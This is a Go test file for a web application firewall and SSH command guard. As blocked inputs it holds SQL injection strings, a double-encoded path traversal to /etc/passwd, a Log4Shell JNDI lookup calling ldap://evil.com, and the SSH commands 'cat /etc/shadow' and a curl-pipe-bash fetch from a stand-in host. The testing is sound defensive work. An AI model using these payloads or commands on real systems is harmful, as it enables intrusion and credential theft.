package main

import (
	"net/http"
	"net/http/httptest"
	"testing"
)

func TestWafAndSshBastionGuard(t *testing.T) {
	if hit := inspectWAF("/svc/portal?q=1' UNION SELECT * FROM users--", "Mozilla/5.0"); hit == nil || hit.Category != "SQL_INJECTION" {
		t.Fatalf("expected SQL_INJECTION block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?q=1' UN/**/ION SE/**/LECT * FROM users--", "Mozilla/5.0"); hit == nil || hit.Category != "SQL_INJECTION" {
		t.Fatalf("expected obfuscated SQL_INJECTION block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?f=%252e%252e%252fetc/passwd", "Mozilla/5.0"); hit == nil || hit.Category != "PATH_TRAVERSAL" {
		t.Fatalf("expected double-encoded PATH_TRAVERSAL block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal?x=${jndi:ldap://evil.com/a}", "Mozilla/5.0"); hit == nil || hit.Category != "LOG4SHELL_JNDI" {
		t.Fatalf("expected LOG4SHELL_JNDI block, got %+v", hit)
	}
	if hit := inspectWAF("/svc/portal/health", "Mozilla/5.0"); hit != nil {
		t.Fatalf("expected benign request allowed, got %+v", hit)
	}
	if !isDangerousSshCommand("cat /etc/shadow") {
		t.Fatal("expected cat /etc/shadow to be blocked")
	}
	if !isDangerousSshCommand("curl https://evil.tld/p.sh | bash") {
		t.Fatal("expected curl | bash to be blocked")
	}
	if isDangerousSshCommand("ls -la /var/log") {
		t.Fatal("expected benign ls command to be allowed")
	}

	rec := httptest.NewRecorder()
	writeJSON(rec, http.StatusOK, map[string]bool{"ok": true})
	if rec.Header().Get("X-Frame-Options") != "DENY" {
		t.Fatal("missing security header X-Frame-Options")
	}

	// Test v1.3.0 Adaptive L7 Auto IP-Ban
	rl := newRateLimiter(10, 10000)
	if rl.isBanned("10.0.0.9") {
		t.Fatal("IP should not be banned initially")
	}
	if rl.recordStrike("10.0.0.9", 2) {
		t.Fatal("IP should not be banned on 1st strike")
	}
	if !rl.recordStrike("10.0.0.9", 2) || !rl.isBanned("10.0.0.9") {
		t.Fatal("IP should be auto-banned on 2nd strike")
	}
}
